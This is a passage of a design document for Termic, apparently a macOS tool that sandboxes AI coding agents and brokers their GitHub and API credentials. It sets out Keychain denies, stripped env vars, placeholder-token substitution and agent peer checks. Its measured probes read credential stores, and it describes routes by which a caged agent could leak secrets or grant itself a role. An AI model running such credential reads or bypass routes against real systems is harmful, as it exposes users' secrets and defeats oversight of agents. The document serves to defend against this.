  config. **Open decision for the maintainer**: take that breakage, or
  keep the filter route open. Turning filters off outright is not an
  option either, it would break git-lfs repos.

**SecurityServer is not denied.** It was, until 2026-10-23, and that
broke Secure Transport everywhere in a blocked cage: system curl with
`CURL_SSL_BACKEND=secure-transport` (or its default; Apple's curl lists
Secure Transport first) and Apple git against any host failed with
"Couldn't understand the server certificate format". Go, node, python
urllib and curl on LibreSSL were unaffected, which is why the table
above showed 200s. Forcing OpenSSL is not an answer: it trusts
`/etc/ssl/cert.pem` instead of Apple's trust store, so it misses
distrust decisions such as the October 2026 emSign removal. Codex and
sandbox-runtime keep `SecurityServer` "for TLS"; this is that case.

The legacy login keychain is read by the client process, with securityd
only doing the crypto, so the `~/Library/Keychains` dir deny is what
keeps it out. Measured 2026-10-23 on macOS 26.5 with fake items, the
block as shipped vs the block minus SecurityServer (both with the dir
deny):

| Probe | Block + SecurityServer deny | Block, SecurityServer reachable |
|---|---|---|
| `security find-generic-password -w` | not found | not found |
| python ctypes `SecKeychainFindGenericPassword` | -50 | -25300 (not found) |
| `git credential-osxkeychain get` | nothing | nothing |
| `security list-keychains` | fails | System.keychain only |
| curl, Secure Transport | fails | 200 |
| `/usr/bin/git ls-remote`, Secure Transport | fails | works |

The System keychain stays visible; its items need admin authorization,
and the security agents that would ask for it are still denied.

The dir deny only covers `~/Library/Keychains`. With SecurityServer
reachable, an unlocked keychain kept anywhere else the cage can read
(`security create-keychain <path>`) is decrypted for the agent:
measured 2026-10-23, a fake item in a temp-dir keychain leaked with the
dir deny alone. So the block also emits `KEYCHAIN_FILE_DENY`, a
read+write deny on any `*.keychain` / `*.keychain-db`, extension in any
case, outside `/System/Library/Keychains` and `/Library/Keychains` (roots
and the System keychain). Not all of `/System`: `/System/Volumes/Data`
is another path to every home dir.

Measured 2026-10-23 against a real EnforceFs task profile, fake items in
throwaway keychains, all three blocks (pre-2026-10-23 with the
SecurityServer deny, the dir deny + lowercase rule, and the shipped one):

| Probe | No block | Any of the three blocks |
|---|---|---|
| item in `~/Library/Keychains` | leaked | not found |
| same, via `/System/Volumes/Data<path>` | | not found |
| `ln` it out of `~/Library/Keychains` | linked | `ln` refused |
| keychain in `$TMPDIR`, `.keychain-db` | leaked | not found |
| keychain in `$TMPDIR`, `.KEYCHAIN-DB` | leaked | not found |
| `security list-keychains` | login + System | login + System (old block: fails) |
| curl / Apple git, Secure Transport | works | works (old block: fails) |

Two things that table does not say. `list-keychains` still printing the
login keychain is not a leak, items in it are not found, so it is no use
as a test signal. And the lowercase-only rule also refused the
`.KEYCHAIN-DB` read, for a reason not pinned down; the rule matches any
case explicitly so the result does not rest on that. The limit: a
keychain saved under a non-keychain name outside `~/Library/Keychains`
is not caught, since the profile matches names and does not enumerate
the user's keychains. `keychain_block_cuts_off_the_keychain_in_the_cage`
repeats the inside, hard-link and both outside probes with controls.

**Why the dir is not read-only for everyone.** With the services
reachable and the dir read-only, `security add-generic-password` fails
(`SecKeychainItemCreateFromContent: UNIX[Operation not permitted]`): the
legacy keychain is written by the client process, not by securityd. An
agent keeping its login in the Keychain would fail to persist an OAuth
refresh and log itself out later. So the dir deny only ships with the
Mach deny.

**Cost.** Agents that keep their login in the Keychain lose it in a
blocked task. claude: one `/login`, stored in its config dir. codex:
already a file. gemini: expected to fall back to its encrypted file
store (unverified; `GEMINI_FORCE_FILE_STORAGE=true` forces it). copilot
and muse: Keychain-backed, fallback not measured. The file login is the
agent's own token, which it can use anyway; what the block protects is
everyone else's credentials. claude's `/login` lands in the config dir
the task uses, which for the default account is the shared `~/.claude`:
the file outlives the task and every task on that account reads it. It
is not retroactive: a copy of `login.keychain-db` made while the task
was open stays readable. It does not cover secrets reached other ways
(inherited env, anything on the allow-list such as `~/.local/share`).

**Open: the default.** Leaving it off means every enforced task can read
the Keychain items above. Turning it on for new tasks is the better
posture once every built-in agent has a measured file fallback; until
then it is opt-in. A stopgap that needs no termic change:
`gh auth login --insecure-storage` and `credential.helper store` move
those two credentials into files the cage already denies.

## Env vars kept out of agents

Termic launched from a shell (`make local-beta`, `open` from a terminal) inherits
that shell's exports, and every agent it spawns inherits them in turn. A
`GITHUB_TOKEN` exported for the user's own `gh` then sits in a caged agent's
environment, where the cage cannot stop it leaving through an allow-listed
host. A Dock launch gets launchd's bare env and has nothing to keep out. Code:
`src-tauri/src/env_guard.rs`, applied in `pty_spawn`; UI: the Env vars tab
of Settings > Secrets, and the "Inherited from Termic" list on each agent's
card (its "Edit the list" link opens that tab). The tab's tip lists the
built-in names from `ENV_GUARD_BUILTIN` in `secretsSettings/model.ts`, which
`model.test.ts` pins to `env_guard::BUILTIN`.

**What is on the list.** A name in `env_guard::BUILTIN` (credentials with no
recognisable value shape: `GITHUB_TOKEN`, `AWS_SECRET_ACCESS_KEY`, ...), a
value `secrets::token_prefix` recognises under ANY name, or a name the user
added (`Settings.env_guard`). The UI only ever sees names: `env_guard_list`
reports why a var is listed, never any part of its value.

**Who it is kept from.** Caged agents by default. A rule with `all` keeps a
var from every agent tab, caged or not, including the login-shell delta an
uncaged spawn otherwise gets; a name the user adds starts at `all`. "Caged"
is the task's intended mode (`effective_sandbox_mode() != Off`), so a
provision that failed and fell back to an unsandboxed spawn still keeps
caged-only vars out.

**What always wins.** `Agent.pass_env` (the user passed that var to that
agent) and the agent's own login var (`env_guard::own_login`, by base agent
id, so a clone inherits it: `ANTHROPIC_API_KEY` for claude, `OPENAI_API_KEY`
for codex, ...). The per-spawn overlay (`Agent.env`, a task's `.env`) is
applied after the inherited env, so a value typed there arrives regardless.
The broker's own `env -u` in `wrap_command` runs after all of this, so a
brokered spawn never gets the real GitHub token even when it is passed
through.

**Out of scope.** The AuxTerminal, scripts and shell tabs see everything:
they are the user's, not the threat model. Docker needs nothing, since a
container never gets host env (only `TERM` and the relocation vars). The
one exception is a shell the user started with a Secrets role: it loses
what its role's recipes strip (`GH_TOKEN` and friends, an API key's own
vars), and nothing else (see "Shells" below).

## Credential broker (Secrets roles)

A task with a Secrets role lets its caged agent USE a GitHub login or
an API key without ever holding it. Code: `src-tauri/src/broker/`, wired in
`sandbox::provision` / `wrap_command`, MITM hook in `proxy.rs`.

**Only the user changes a running agent's role.** A role switch reaches
running agents from their next request with no restart in between (see
"Rules" below), so nothing may let an agent make one for itself. Two
things guarantee that today, and both must hold: `Task.role` lives in the
task file under the data dir, which every enforcing profile denies for
read and write as its final rule, and a caged agent has no control
plane (see "Settled: a caged agent gets NO channel to another agent"), so no
CLI or MCP verb reaches `task_set_role`. `termic prop` / MCP `task_prop`
with a `role` key is a sidebar label on the agent's tab, not the Secrets
role. Anything that gives a caged agent a write path to the task file, or
a verb that sets the role, turns a role edit into a self-grant.

**When it applies.** Seatbelt Enforce or EnforceFs, the Keychain block
on (`sandbox::blocks_keychain`), and the task's own role (`lib.rs`
`spawn_broker_setup`, every agent of the task runs it). Defaults are
read only at creation: a task created with no role is given the
project's default, else its primary agent's, else No secrets
(`seed_task_role`), so a default changed later never moves an existing
task. An
agent that can read the Keychain can read the real token itself, so
without the block the spawn is exactly what it would be with no role.
Agent PTYs get it through `provision`; a shell (a main-area shell tab or
the bottom split) gets one only when the user starts that shell with a
role (see "Shells" below), and no default ever applies to one. Scripts
never do.
Docker never gets a role (no proxy there yet). So picking a role in a
task dialog (New Task, Edit, Schedule) or the cage chip's popover moves
an uncaged or Monitor draft to Enforcing (FS) and ticks the block, and
the picker says so before the click; the Edit dialog and the chip save
the sandbox before the role, because `task_set_role` refuses a role until
the task blocks the Keychain. On a live task they also say, before the
click, whether a switch reaches the running agent now or waits for a
restart (`broker_role_preview`), and a plain Save that would hand it a
secret the saved role did not hold asks first (ui.md "One Secrets role
picker"). A save that takes the cage or the block away drops the role,
and the running agent loses its secrets from its next request while the
cage change itself waits for a restart; the Sandbox dialog, the Edit
dialog and the chip say so before the save (a move to Docker respawns the
agents instead, and its note says only that the role goes).

**Per agent spawn**, owned by the `SandboxBundle` and dropped with it:

- a placeholder per slot, `termic_ph_` + 32 hex chars. A slot is one
  of the spawn-time role's secrets reduced to its delivery shape
  (`broker::recipe::SlotShape`: recipe, hosts, and for an API key its
  env var, base-URL env var and base URL). Env, CA, proxy and profile
  are built from slots only, never from a `SecretDef`, so they never
  change for the life of the spawn. Which secret stands behind a slot
  is decided per request (see "Rules" below);
- a dir `/private/tmp/termic-<uid>/<12 hex>/` (0700; the base dir is
  refused if it is a symlink or not ours) holding `gh/config.yml`,
  `gh.sock` (0600) and, for git, `ca.pem`. Short because macOS caps a
  socket path at 104 bytes. Drop unlinks the socket and removes the dir,
  and a broker that fails to start removes its dir too;
- every Enforce / EnforceFs profile denies the whole base
  `/private/tmp/termic-<uid>` after the runtime allows (which open
  `/private/tmp` read+write). All agents run as one uid, so without it one
  task's agent could rewrite another's gh config (repoint its socket, set
  a pager that runs inside it), swap its CA bundle, or unlink its socket.
  The same profiles also deny outbound to any unix socket under the base
  (after every network allow, ahead of the control-plane deny), so not
  reaching another spawn's socket rests on neither the file deny nor a
  peer check;
- a brokered profile then re-opens only its own dir, appended last: read on
  the dir, rw only on `gh/` (gh's config dir), outbound to its socket. The
  socket and CA files stay read-only, so the agent cannot unlink or swap
  them. Those rules follow the control-plane deny (different path, so that
  deny still holds);
- env: `env -u` for `GH_TOKEN`, `GITHUB_TOKEN`, `GH_ENTERPRISE_TOKEN`,
  `GITHUB_ENTERPRISE_TOKEN` (they would otherwise be inherited from
  Termic's own env), then `GH_TOKEN=<placeholder>`, `GH_CONFIG_DIR`,
  `GH_NO_UPDATE_NOTIFIER=1`, and env-only git config appended after any
  inherited `GIT_CONFIG_COUNT`: `credential.helper=` (reset), a
  `credential.https://github.com.helper` answering `x-access-token` +
  the placeholder, and for `https://github.com/` `sslCAInfo`, `proxy`,
  `proxyAuthMethod=basic` and `sslBackend=openssl`. The last was added
  when the Keychain block still denied `com.apple.SecurityServer`, which
  Secure Transport needs (see "SecurityServer is not denied"). It stays:
  this leg only trusts the spawn CA, and the broker verifies the real
  github.com with the platform verifier, so Apple's trust store still
  decides. Scoped to the URL (verified: a bogus scoped value breaks only that
  host), so every other host keeps the user's backend. A git whose curl
  lacks OpenSSL fails here instead (Apple git verified; Homebrew's curl is
  built on OpenSSL but was not tested);
- for an API key: `env -u` its own env vars too (Termic's env may hold
  the real `OPENAI_API_KEY`), then `<env>=<placeholder>`, its base-URL
  var at the endpoint below, and the env-proxy vars below.

**gh** reads `http_unix_socket` from its config and sends plaintext HTTP
to the socket; the broker dials verified TLS upstream (rustls + the
platform verifier, aws-lc-rs). The peer is checked with `LOCAL_PEERPID`
against the task's registered root pids (`sandbox::pid_in_task`): its
parent chain, or else its session id, since an orphan is reparented to
launchd but keeps the session portable-pty `setsid()` started. Any other
process gets 403 and a Suspicious `wrong_peer`. Hosts no secret
covers are forwarded only if the task's allow-list matches (EnforceFs:
any), with no substitution; a 401 from one is recorded as "no secret".

**git** is pointed at the task's proxy with credentials only it has
(`http.https://github.com/.proxy=http://termic:<marker>@127.0.0.1:<port>`,
sent up front because of `proxyAuthMethod=basic`; verified with Apple
git 2.50.1). A CONNECT to a bound host on 443 carrying them, from a
process of the task ("TCP peer check" below), is terminated with a leaf from a per-spawn CA name-constrained to the
bound hosts (key in memory only), ALPN http/1.1. Every other CONNECT,
including other tools going to github.com, is the blind tunnel it
always was, so nothing else ever sees the CA. In Enforce this is the
existing proxy; EnforceFs has none, so a role with a MITM delivery
(git, or an API key's env proxy) starts an allow-all one.

**API keys** (recipe `api_key`) reach the broker two ways, and the
real value goes into the one header the secret names (`authorization:
Bearer`, `x-api-key`):

- **Base URL.** `OPENAI_BASE_URL` (whatever var the secret names) is
  `http://127.0.0.1:<port>/<marker>/<host><path>`, a per-spawn plaintext
  loopback listener (`broker/baseurl.rs`) the profile allows outbound
  to. The broker strips `/<marker>/<host>`, sets `Host`, and dials
  verified TLS to that host; a host the secret is not bound to over
  this route is a 403 `not-bound`, so the endpoint never forwards
  elsewhere. No CA is involved, so this reaches Go and Rust clients
  the MITM cannot. The client must be a process of the task (see "TCP
  peer check" below), checked before the connection takes a slot, and
  the request must carry the random marker; failing either is a 403
  and a Suspicious `wrong_peer`.
- **Env proxy.** `HTTPS_PROXY` / `https_proxy` carry a SECOND set of
  proxy credentials, distinct from git's, and `SSL_CERT_FILE`,
  `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE` point at a bundle of the trust
  the agent would have had (the first of those vars already set in
  Termic's or the login shell's env, so a corporate CA survives, else
  `/etc/ssl/cert.pem`) plus the spawn CA (those vars replace the trust
  store), and `NODE_EXTRA_CA_CERTS` at any extra certs it already named
  plus the CA (it adds). A CONNECT is
  MITM'd only when its credentials match the delivery that binds the
  host: git's never open an API key's host and HTTPS_PROXY's never open
  github.com, because a Go tool on `HTTPS_PROXY` ignores the CA vars on
  macOS and would fail TLS against a host it used to tunnel to.
  `NO_PROXY` covers loopback, so base-URL requests go direct.

**TCP peer check.** The base-URL endpoint, git's proxy and the env
proxy are TCP, which has no `LOCAL_PEERPID`, so the broker names the
peer itself (`sandbox::tcp_peer_in_task`, libproc in `procmon.rs`): it
looks for the process holding the client end of the connection: a TCP
stream socket (`SOCKINFO_TCP`, `SOCK_STREAM`, `IPPROTO_TCP`) whose local
address and port are the peer's and whose remote address and port are
the listener's, the whole 4-tuple, with the address form taken from
`insi_vflag` so a v6 socket is never read as v4. A UDP socket on the
same ports does not count. Only the task's own tree is searched:
its registered roots and their descendants (`PROC_PPID_ONLY`), then, on
a miss, launchd's children whose session id is a root's, the same two
ways `pid_in_task` accepts a pid. A process outside the task is never
found, and the pid found still goes through `pid_in_task`. Anything
else is a 403 and a Suspicious `wrong_peer`. Measured on an Apple
silicon Mac (release build): about 12us when the client is in the tree,
about 90-100us for an orphan or a miss (both list launchd's children),
and about 100us more for each tree process holding ~60 sockets. Well
under a millisecond for a normal agent tree, so nothing is cached.

It runs on the base-URL endpoint's accept thread, before the connection
takes one of its 64 slots, so a same-user process can neither spend the
secret nor crowd the endpoint out. On the task's proxy it runs only for
a CONNECT carrying this spawn's git or env-proxy credentials, the ones
the broker would MITM; every other CONNECT is the blind tunnel it
always was, for any process. The path marker and the proxy credentials
are still checked too.

What is left: any process of the same task passes, which is intended
(every tool the agent runs may use its role). Off macOS there is no
lookup (`Deps::tcp_peer` is None) and these deliveries stay on their
markers alone. A process that `setsid()`s and is then orphaned has left
the tree and is refused, as `pid_in_task` refuses it. A base-URL client
refused on accept may see a reset instead of the 403 if it had already
sent its request, because the refusal does not read it; the Suspicious
row is the record either way.

**Substitution** happens in one spot per delivery and only when the
broker dials a bound host itself, with the value of the live secret
behind the slot (its Keychain item and, for an API key, its header and
scheme, read per request): `Authorization: token|Bearer <ph>` on
gh's socket, the Basic password (re-encoded) on git's MITM, never the
other way round, and an API key's named header on its two deliveries
(present exactly once, or nothing is swapped). Any other header keeps
the placeholder. Deliveries,
their spot, the env each recipe strips and which classifiers its rules
get (GraphQL, git) are one table per recipe in `broker/recipe.rs`. A spawn's placeholder seen anywhere (headers, decoded Basic,
the URL) on a host its secret is not bound to, or in a plain-HTTP proxy
request, is refused 403 and recorded Suspicious
`placeholder_unbound_host`. A CONNECT tunnel to an unbound host is
opaque TLS, so attempts there are not seen (the placeholder is worthless
there anyway).

Refusals carry `X-Termic-Secrets: <kind>`: `bad-request` (400, 405,
413), `paused`, `wrong-peer`, `placeholder-unbound-host`, `not-bound`
(a base-URL host no slot reaches over that route), `not-in-role` (the
live role has no secret for this slot and host), `blocked-by-role`,
`keychain-unreadable` (503) and `upstream-failed` (502). An allow-list
refusal on a host no secret stands behind is the cage's own
`X-Termic-Sandbox: blocked-by-allowlist`.

**Requests are parsed strictly**: HTTP/1.1, one per connection,
`Connection: close` forced, origin-form only, exactly one Host, at most
one Authorization, no CL+TE, no TE but exactly `chunked` (passed through
untouched, framing checked so nothing after the body rides along), head
capped at the proxy's 16 KiB. Paths GitHub might read differently than
the rule glob are refused 400 before any rule runs: encoded `/` or `\`,
a raw `\`, `.` / `..` segments (raw or `%2E`), `//`, a literal `*`,
and `#` / `;` (a server that cuts the path at a fragment or a matrix
parameter would run a route the rules did not see).
Escapes of unreserved characters (`%6D` for `m`) are decoded first, and
the decoded path is what both the rules and upstream see; a path whose
decode would build a new escape (`%%36D`) is refused.
Redirects are never followed: a 3xx goes back to the client.

**Rules** are read per request (the task's own file + settings re-read
from disk, so edits apply to the next request). So is the role: an
agent's request is judged under the task's role as saved when it
arrives (`broker::live_view`, resolved like a spawn's, Keychain block
included), so a role switch reaches every running agent of the task
from its next request. A shell keeps the role it was started with (see
"Shells" below). A task file that is gone, a role that was deleted or
no longer applies, and settings that fail to parse all read as No
secrets, never as the spawn-time role.

Per request the broker takes the slot covering the host, then the live
role's one secret that fits it (`SlotShape::fits`: the same shape in
everything but hosts) and also covers the host, and judges the request
with that secret's rule sets and that role's rules. So these apply from
the next request: a switch between roles that differ only in rules, a
swap to another secret of the same shape (a second GitHub login, a
second key on `OPENAI_API_KEY`), any narrowing (fewer secrets, fewer
hosts, No secrets), and an edit to a secret's Keychain item or header.
A secret with no fitting slot (a GitHub secret on an agent started with
only an API key, a new env var or base URL) and hosts outside the slot
wait for a restart, since the env the agent holds was built for the
slot.

When the live role has no fitting secret for the host, a request that
carries the slot's placeholder is refused 403 `not-in-role`, the body
naming the role (or No secrets) and the host. It is not Suspicious: the
placeholder went where its slot reaches. A request without it is
forwarded as any host no secret stands behind would be (the allow-list
in Enforce, any host in EnforceFs, a 401 recorded as "no secret"), so a
public `git clone` through the MITM keeps working under No secrets. The
base-URL endpoint refuses `not-in-role` either way, since it only
exists to forward for a secret. What a running agent cannot serve is
`broker_counts.pending`: the ids of the live role's secrets some live
spawn has no fitting slot for, or whose hosts reach past it (the same
`fits` the broker uses). A pending secret can still be in use: the
broker picks per spawn and per host, so one agent or one host may carry
it now (`broker_counts.serving`). An agent that blocks the Keychain but has no
broker (it started on No secrets, or its broker failed to start) holds a
`broker::LiveHold` from `provision`, so it counts in `broker_counts.live`
and the whole live role is pending for it; it never counts as brokered,
so it neither keeps events alive nor turns Keychain denies Suspicious.
The cage chip reads "restart to apply" while `pending` is not empty.
Task allows
first, then the role's rule set for (secret, host), first match, then its
fallback. A (secret, host) with no rule set takes the role's default: deny
when any of the role's sets falls back to deny (the role was written
deny-by-default, like the Reviewer starter, so a host added later never
opens up), allow otherwise. A popover allow that creates a set gives it
that default as its fallback. A mutation the classifier cannot name
(unparsed, an unknown fragment, past the depth or visit caps, a non-POST
`/graphql`, an empty mutation) is denied unless a rule allows `MUTATION *`,
whatever the fallback and the task allows: it could hide the very mutation
a named DENY is there for, and the popover refuses to allow one by name.
Host matching ignores case, and
`settings_save` refuses a host that is not a lowercase DNS name, a rule
with no method, and an empty pattern on anything but `QUERY` (an empty
pattern matches every path). A rule with `disabled` set stays in the list
and is skipped. `TRACE`, `TRACK`, `CONNECT`, and a method spelled like a
pseudo-verb (`QUERY`, `push`) are refused 405 on bound hosts: the first
two echo the request, swapped header included, and the last would be
judged as that pseudo-verb. A bound host with its own echo or debug route
would still hand the value back; nothing in the broker can see that.
Methods are HTTP verbs, `*`, `QUERY` / `MUTATION` for `POST /graphql`
(body buffered up to 1 MiB, larger is 413; mutation names are the
top-level fields, resolved through aliases and fragments; anything that
does not parse, or holds no operation, counts as an unknown mutation, and
so does one nested deeper than 64 selection sets or needing more than
10,000 visits to expand its fragments, so a hostile body cannot overflow a
thread's stack or fan out exponentially; comments end at `\r` as well as
`\n`), or `fetch` / `push` for
git (`git-upload-pack` / `git-receive-pack`, pattern globs
`owner/repo`). Globs: `*` one segment, `**` any, case-insensitive
(GitHub resolves owner and repo that way, so `ACME/prod` must hit a rule
written for `acme/prod`); a trailing `/` is dropped before matching.
Matching is asymmetric so a rule is always read the strict way. An
ALLOW matches only what a request does (`QUERY`, `MUTATION <name>`,
`fetch` / `push <repo>`, or a plain HTTP verb and path), and its `*`
method means any HTTP verb, never a pseudo-verb: `ALLOW * /**` or
`ALLOW POST /**` cannot let a mutation or a push through. A DENY also
matches the HTTP request carrying a GraphQL or git operation, and its
`*` matches everything: `DENY POST /graphql` still stops GraphQL. Any non-POST
request to `/graphql` is an unknown mutation, a doubled `service=` on
`info/refs` is a push if any value is receive-pack, and method overrides
(`X-HTTP-Method-Override` and friends, `_method=`) are refused with a
400, so upstream never runs a verb the rules did not judge. A deny is a 403 with
`X-Termic-Secrets: blocked-by-role` and the body
`blocked by Termic role "<name>" (<METHOD> <path>)`.

**The Keychain read** (`security-framework`, explicit account, gh's
`go-keyring-base64:` unwrapped) is cached 60s in memory. gh's items
(`gh:*` generic passwords) are the exception: they are read through
`/usr/bin/security find-generic-password -w`, because go-keyring writes
them with that tool and so their ACL trusts it, not Termic. Read that
way there is no "Termic wants to access" prompt on any build, and it
opens nothing a same-user process could not already do. `security`
exits with the low byte of the OSStatus (44 is not found). A locked,
missing or denied item fails closed with a 503 naming the secret, and
so does a value holding a control character (it would split the header
it lands in). A pasted value (an API key, or a GitHub token for a secret
that does not point at a gh login) is written by `secret_store` as a
generic password `termic:<id>` / `termic`, the only items Termic owns,
labelled `Termic: <secret name>` (the label is what the access prompt
and Keychain Access show; the service stays the id, so a rename does not
lose the item, and the label catches up on the next Replace value);
removing the secret deletes it. The e2e build keeps those items in
memory.

**Where owned items live.** `secret_store` writes to the data protection
keychain first (`kSecUseDataProtectionKeychain`), where access is by code
signature and keychain access group, not a per-item ACL: Termic's signed
build reads with no "wants to access" prompt, and no other same-user
process can ask for the item at all (in the login keychain one can, and
the user may click Allow). A build without the entitlement (`tauri dev`,
contributor and ad-hoc builds) gets errSecMissingEntitlement (-34018) and
falls back to the login keychain; that error and only that one, so a
locked keychain is still reported instead of quietly moving stores. The
secret saves the kind the write returned (`protected` or `generic`), and
reads and deletes go to that store. After a write the other store's copy
of `termic:<id>` is deleted, so a Replace on a build that changed stores
leaves one item; removing a secret deletes from both.
`secrets_protected_available` reports which case this build is in. Items
are written without `kSecAttrSynchronizable`: an agent-scoped token has
no business in iCloud. No custom keychain (`SecKeychainCreate`): that
API is deprecated, and Apple's direction for new code is the data
protection keychain (TN3137). The cage blocks that keychain too (-25291
above); the broker reads outside the cage, so nothing it relies on
changes. Signing for it needs a Developer ID provisioning profile.

**Events** (per task, in memory, never a header value): Used (per secret
and host, by method or fetch/push), Blocked, No secret, Suspicious
(`placeholder_unbound_host`, `wrong_peer`, and `keychain_denied`: a
brokered task's path deny under `~/Library/Keychains`). Used and Blocked
rows name the role that judged the request, the live one when it
arrived. After a switch older rows keep the old role, and a role-scoped
Allow from one lands on that role, which is what its button says.
Each map keeps at most 200 rows (oldest evicted) and clips fields to 512
bytes, since paths and hosts are agent-chosen. Cleared at `provision` only
when none of the task's agents still holds a broker, so a second tab or a
restart keeps a running agent's evidence; an Allow clears the rows it
covers. Pause refuses every brokered request of the task until resumed,
live.

**The cage chip** (`CageChip.tsx`, state in `lib/cageChip.ts`, a vitest
table per state) is the status bar's one control for what an agent can
reach, as one pill with two targets. The left part reads `[shield] <mode> ·
[key] <role>` ("Sandbox off · No secrets" when nothing is set; "No
secrets" only shows when a role exists to pick), then "restart to apply"
when something saved waits for a restart (secrets of the role a running
agent has no slot for, `broker_counts.pending`, or a store block the
live agent predates). The role part always names the task's saved role:
a role switch the running agent's slots can carry applies from its next
request and leaves nothing to restart. When only some secrets wait, the
popover's banner names them and says the rest of the role applies now;
when all of them do, it says the role applies on restart and the running
agent has no secrets. That second case covers an agent that blocks the
Keychain but has no broker (started under No secrets, or its broker
failed to start): it holds a `LiveHold`, so it counts in `live` and a
role picked while it runs reads "restart to apply" instead of looking
applied. The footer polls `broker_counts` while the task has a role or
blocks the Keychain, so a task switched to No secrets keeps showing its
running agent's suspicious and blocked counts in the tail. A role set
but unable to apply (no store block, Monitor, Docker) is struck through
in amber. The right part,
the tail, is the one thing that needs you, highest first: `N suspicious`
(red, pill tinted), `paused`, then one `N blocked` that adds the cage's
denies to the role's blocks (`N accesses` in Monitor); it is absent when
nothing does.

The left part opens **Settings**, a compact popover with no lists: one row
per setting, each led by the glyph the chip and the sidebar already use.
Sandbox mode is five glyph buttons (Off, Monitoring, Enforcing FS,
Enforcing, and Docker once it is offered), the credential-store block a
lock switch (only inside the enforcing modes), the Secrets role the one
role list with an "Edit <role> in Settings" link, and YOLO a bolt switch
(forced on, disabled, inside a cage). Edits are a draft until Save or Save
& restart: picking a role on an uncaged draft turns on Enforcing FS and the
block, leaving the cage or the block takes the role with it, and a role
saved where it cannot apply offers "Turn both on". Docker switches at once
with its own confirm, as in the Sandbox dialog. "Sandbox settings…" opens
that dialog for the allow-lists.

The tail opens **Cage activity** (`CageActivity.tsx`), a wide panel that floats
above the task's status bar, inside that task's column, and blocks nothing
(no dialog, no backdrop: it takes focus when it opens and hands it back to
where it came from, usually the terminal, when Esc from inside it, its ✕,
or the tail again closes it). It lists what the agent AND
the task's role shells were blocked from, flagged for, or used, one table
of one-line rows: when, times, kind, what and the row's action, each
with a status stripe (amber blocked, green allowed, red suspicious). Every
header sorts (a click sorts, a second flips, a third goes back to newest
first). Clicking a row opens its detail under it, one at a time: a
header (the whole request, why, and who / process / when on one line)
over two equal panels. The left is the evidence: the role's rules for that
host with the one that matched marked, the allow-lists a host was checked
against, a path's segments (where you pick the file or a folder above it;
the home folder and top-level folders are never offered), the role's
secrets for a host with none. The right is the decision: the scopes as a
radio list with an Allow, saying when it takes effect (a rule from the
next request, a host or path at the agent's next restart), or once
allowed, where and an Undo.
An allowed row stays, its button a green "✓ Allowed · <scope>" that
undoes it (`sandbox_remove_allowed`, `broker_unallow`). "Allow by
default" on the filter row sets what an Allow button's face does, for
hosts and paths and for secret requests; not set (the default) means
every Allow asks, and the ▾ always allows somewhere else for that row
only. A shell's request always asks, since its role may be shared. One row
of filters: keyword, show (blocked, suspicious, used) as a segmented
control, then kind (network, file, role rule, no secret), who, role and
time window as compact menus that name their value. A shell's tab badge opens it pre-filtered to that shell. Pause sits in its header and belongs to the shell picked in Who,
else the agent. In Monitor it shows the access view (aggregate and
detailed, with its recording filters) instead of the agent's rows. It polls
once (cage lists plus every broker key's events and counts, 1.5s) only
while open; the chip rides the footer's 2s tick. The command palette
reaches it too ("Sandbox and secrets activity").

**Allow scopes** are per row kind, on a split button whose label carries
the remembered scope ("Allow · this project", "Allow · Reviewer"); the
caret lists the scopes that row can take, and a pick there both allows and
becomes that kind's memory. Cage hosts and paths: this project (writes the
task and the project, `task_sandbox_add_allowed_*`), the agent in every
project, or `.termic.yaml`, remembered in `prefs.allowScope`, which starts
empty: with nothing remembered a click opens the menu instead of acting.
Role rules: this task or everyone on the blocking role, remembered in
`prefs.secretsAllowScope` (default the role). No-secret rows only offer
Grant. A role-rule Allow applies to the next request; a host or path Allow
lands on the next spawn, as before.

**Listeners** (gh socket, base URL) share one accept loop
(`broker/accept.rs`): shutdown is a self-pipe, never a connection to the
listener's own path, so an unlinked socket cannot hang the drop; an accept
error backs off 50ms instead of spinning; at most 64 connections per
listener, and the gh socket's pid check runs before a connection takes
one. Client sockets time out after 15s idle while sending the request
(60s on writes), upstream ones after 120s / 60s. The
per-spawn CA and its leaves are valid from a day ago to 90 days out.

### Shells

A shell gets nothing until the user assigns a role to that shell.
`SpawnArgs.shell_secrets` (`{ task_id, tab_id, role }`) is the only way
in; without it the spawn is exactly what it always was: no broker, no
proxy, no placeholder or CA env, no root pid (`plan_shell_secrets`, pure,
so that is a unit test). It never comes with `task_id` (that would be an
agent, which gets its role from the task), and off macOS, or with a role
or task that no longer exists, the spawn fails. So does a role that fails
to start, instead of falling back to a plain shell: a silent plain shell
would leave the user's real `gh` login in play while the tab claims a
role. Agents keep their "secrets lost, spawn kept" behaviour.

- **Own identity.** The broker key is `shell:<task_id>:<tab_id>`
  (`broker::shell_key`), used everywhere the broker takes a task id:
  root pid registration, events, counts, pause, the peer check. A shell
  never shares the agent's identity, so it never passes the agent's peer
  check and its requests never count on the agent's chip. A shell key
  has no task to follow (`broker::live_view`), so a shell gets the live
  rules of the role it started with and no task allows; a switch of the
  task's role does not move it.
- **No cage.** `sandbox::provision_shell` reuses the broker start without
  Seatbelt: no profile, path watcher or Keychain hold, and an allow-all
  proxy only when the role has a MITM delivery (git, an API key's env
  proxy), as EnforceFs does. The `ShellBundle` rides the PTY slot, broker
  dropped before proxy.
- **Env.** `sandbox::wrap_shell_command` is `env -u <strip_env>
  TERMIC_SECRETS_ROLE=<role name> <broker env> <shell>`: none of the
  cage's vars (`TERMIC_SANDBOX*`, the generic `http_proxy`). The env
  proxy's `HTTPS_PROXY` and CA vars are part of the broker's own env, so
  both wraps share them. The shell's rc files run after that, so a
  `~/.zshrc` that exports `GH_TOKEN` wins; gh then sends that token to the
  socket, which forwards it untouched (as it always has) and records a
  `foreign_token` event (host and count, never the value;
  `BrokerCounts.foreign_token`). On an agent it shows under Suspicious;
  on a shell it drives the rc-file banner. An rc file that overwrites
  `HTTPS_PROXY` cannot be detected.
- **Allow.** A shell's blocked row only takes the `role` scope:
  `broker_allow` with the shell's key as `id`, like every `broker_*`
  command; the task (and so the profile) is read off the key.
- **Lifetime.** A shell key belongs to one tab. `pty_kill` drops its
  broker and root pid at once, not after the kill grace, so a Restart's
  new shell never shares the key with the dying one, and forgets its
  events and pause; archive forgets every shell key of the task. A
  task-level pause also pauses its shells.
- **Activity.** `broker_all_events` returns shell keys too; Settings >
  Secrets > Activity shows one as "<task> › shell".

**UI.** The role is chosen per shell, at start, and nowhere else: the
⌘T launcher (main area, or the pane it was opened from), where → on the
Terminal row swaps the list for the roles and typing a role name finds
"Terminal as <role>"; the default list never carries a role, so every
